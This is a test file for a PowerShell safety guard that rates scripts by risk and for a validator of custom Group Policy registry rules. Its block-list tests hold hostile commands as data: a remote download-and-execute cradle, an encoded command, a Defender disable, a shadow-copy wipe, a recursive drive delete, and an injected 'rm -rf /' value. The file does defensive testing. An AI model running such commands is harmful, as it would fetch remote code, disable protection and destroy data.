import test from "node:test";
import assert from "node:assert/strict";
import { analyzePowerShellScript, validateCustomGpoRule } from "./powershell-guard";

test("PowerShell guard allows safe read-only audit scripts as Low risk", () => {
  const res = analyzePowerShellScript(
    'Get-LocalGroupMember -Group "Administrators" | Select-Object Name, PrincipalSource'
  );
  assert.equal(res.allowed, true);
  assert.equal(res.riskTier, "Low");
  assert.equal(res.requiresTwoPersonApproval, false);
  assert.equal(res.findings.length, 0);
});

test("PowerShell guard marks operational service restarts as Medium and AD/Registry mutations as High (Two-Person)", () => {
  const med = analyzePowerShellScript("Restart-Service -Name Spooler -Force");
  assert.equal(med.allowed, true);
  assert.equal(med.riskTier, "Medium");
  assert.equal(med.requiresTwoPersonApproval, false);

  const high = analyzePowerShellScript(
    'Set-ItemProperty -Path "HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\System" -Name DisableCMD -Value 1'
  );
  assert.equal(high.allowed, true);
  assert.equal(high.riskTier, "High");
  assert.equal(high.requiresTwoPersonApproval, true);
});

test("PowerShell guard blocks malicious cradles, IEX, EncodedCommand, Defender bypass, and shadow-copy wipes", () => {
  const payloads = [
    "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://10.0.0.5/p.ps1')",
    "powershell.exe -EncodedCommand JABhAD0AMQA=",
    "Set-MpPreference -DisableRealtimeMonitoring $true",
    "vssadmin delete shadows /all /quiet",
    'Remove-Item "C:\\" -Recurse -Force',
  ];

  for (const script of payloads) {
    const res = analyzePowerShellScript(script);
    assert.equal(res.allowed, false, `Expected blocked for: ${script}`);
    assert.equal(res.riskTier, "Blocked");
    assert.ok(res.findings.some((f) => f.severity === "blocked"));
  }
});

test("Custom GPO validator accepts valid Registry rules and rejects hive mismatch or unsafe payloads", () => {
  const ok = validateCustomGpoRule({
    titleAr: "منع الطباعة على طابعات USB الشخصية",
    titleEn: "Block Personal USB Printers",
    descAr: "يمنع إضافة طابعات USB غير معتمدة على أجهزة المالية.",
    scope: "Computer Configuration",
    registryPath: "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows NT\\Printers",
    valueName: "DisableUsbPrinters",
    valueType: "REG_DWORD",
    valueData: "1",
    targetOu: "OU=Finance,OU=Corp,DC=nile,DC=local",
  });
  assert.equal(ok.valid, true);
  assert.ok(ok.dryRunLines.some((l) => l.includes("Set-GPRegistryValue")));

  const badHive = validateCustomGpoRule({
    titleAr: "سياسة خاطئة",
    titleEn: "Wrong Hive",
    descAr: "",
    scope: "Computer Configuration",
    registryPath: "HKCU\\Software\\Policies\\Test",
    valueName: "TestVal",
    valueType: "REG_DWORD",
    valueData: "1",
    targetOu: "OU=Finance,OU=Corp,DC=nile,DC=local",
  });
  assert.equal(badHive.valid, false);

  const badDword = validateCustomGpoRule({
    titleAr: "سياسة بقيمة غير رقمية",
    titleEn: "Bad DWORD",
    descAr: "",
    scope: "Computer Configuration",
    registryPath: "HKLM\\SOFTWARE\\Policies\\Test",
    valueName: "TestVal",
    valueType: "REG_DWORD",
    valueData: "abc; rm -rf /",
    targetOu: "OU=Finance,OU=Corp,DC=nile,DC=local",
  });
  assert.equal(badDword.valid, false);
});
